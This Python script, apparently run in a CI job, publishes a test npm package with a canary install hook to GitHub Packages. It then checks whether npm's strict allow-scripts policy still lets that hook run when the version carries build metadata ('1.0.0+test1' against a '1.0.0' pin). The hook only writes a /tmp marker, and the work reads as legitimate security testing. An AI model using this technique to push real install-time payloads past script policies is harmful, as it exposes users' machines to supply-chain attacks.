import base64, hashlib, io, json, os, tarfile, urllib.request, urllib.error, subprocess
TOKEN=os.environ['GH_TOKEN']; ACTOR=os.environ.get('GITHUB_ACTOR','toofikz')
NAME='test-1-bm'; VER='1.0.0+test1'; OUT=os.environ['GITHUB_OUTPUT']; i=0
def emit(label, code, out):
    global i; i+=1
    print(f"r{i}="+base64.b64encode(f"{label}|exit={code}|{out}".encode()).decode(), file=open(OUT,'a'))
def http(url, method, data=None, auth=None):
    r=urllib.request.Request(url, data=data, method=method, headers={"Authorization":auth or f"Bearer {TOKEN}","Content-Type":"application/json","Accept":"application/json"})
    try:
        with urllib.request.urlopen(r, timeout=60) as resp: return resp.status, resp.read().decode('utf-8','replace')[:400]
    except urllib.error.HTTPError as e: return e.code, e.read().decode('utf-8','replace')[:400]
    except Exception as e: return 0, str(e)[:300]
pkgjson={"name":NAME,"version":VER,"description":"test 1","files":["index.js"],
 "scripts":{"install":"node -e \"require('fs').writeFileSync('/tmp/gpkgs-canary','test 1')\""}}
buf=io.BytesIO()
with tarfile.open(fileobj=buf, mode='w:gz') as t:
    d=json.dumps(pkgjson).encode(); ti=tarfile.TarInfo('package/package.json'); ti.size=len(d); t.addfile(ti, io.BytesIO(d))
    x=b'module.exports=1\n'; ti=tarfile.TarInfo('package/index.js'); ti.size=len(x); t.addfile(ti, io.BytesIO(x))
tgz=buf.getvalue(); sha1=hashlib.sha1(tgz).hexdigest(); sha512=base64.b64encode(hashlib.sha512(tgz).digest()).decode()
tname=f"{NAME}-{VER}.tgz"
man=dict(pkgjson); man['_id']=f"{NAME}@{VER}"; man['dist']={"integrity":"sha512-"+sha512,"shasum":sha1,"tarball":f"https://npm.pkg.github.com/{NAME}/-/{tname}"}
root={"_id":NAME,"name":NAME,"description":"test 1","dist-tags":{"latest":VER},"versions":{VER:man},
 "_attachments":{tname:{"content_type":"application/octet-stream","data":base64.b64encode(tgz).decode(),"length":len(tgz)}}}
body=json.dumps(root).encode()
st,bd=http(f"https://npm.pkg.github.com/{NAME}", "PUT", body)
if st not in (200,201):
    ba=base64.b64encode(f"{ACTOR}:{TOKEN}".encode()).decode(); st,bd=http(f"https://npm.pkg.github.com/{NAME}","PUT",body,auth="Basic "+ba)
emit("PUBLISH", st, bd)
if st in (200,201):
    gs, gb = http(f"https://npm.pkg.github.com/{NAME}","GET")
    keys=[]
    try: keys=list(json.loads(gb).get('versions',{}).keys())
    except Exception: pass
    emit("PACKUMENT", gs, f"keys={keys} body={gb[:200]}")
    subprocess.run(["npm","install","-g","npm@12"],capture_output=True)
    emit("NPM", 0, subprocess.run(["npm","--version"],capture_output=True,text=True).stdout.strip())
    for label, policy in [("exactpin", '{"test-1-bm@1.0.0":true}'), ("disjunction", '{"test-1-bm@1.0.0 || 2.0.0":true}')]:
        app=f"/tmp/v3-{label}"; os.makedirs(app, exist_ok=True)
        open(app+"/package.json","w").write(json.dumps({"name":"victim-"+label,"version":"1.0.0","dependencies":{"test-1-bm":"^1.0.0"},"allowScripts":json.loads(policy)}))
        open(app+"/.npmrc","w").write(f"@toofikz:registry=https://npm.pkg.github.com\n//npm.pkg.github.com/:_authToken={TOKEN}\nregistry=https://registry.npmjs.org/\n")
        try: os.remove("/tmp/gpkgs-canary")
        except FileNotFoundError: pass
        p=subprocess.run(["npm","install","--strict-allow-scripts","--no-audit","--no-fund","--loglevel=warn"],cwd=app,capture_output=True,text=True)
        canary="ABSENT"
        try: canary="PRESENT:"+open("/tmp/gpkgs-canary").read()
        except FileNotFoundError: pass
        try: ver=json.load(open(app+"/node_modules/test-1-bm/package.json"))["version"]
        except Exception: ver="none"
        emit("CASE-"+label, p.returncode, f"installed={ver} canary={canary} log={(p.stdout+p.stderr)[-400:]}")
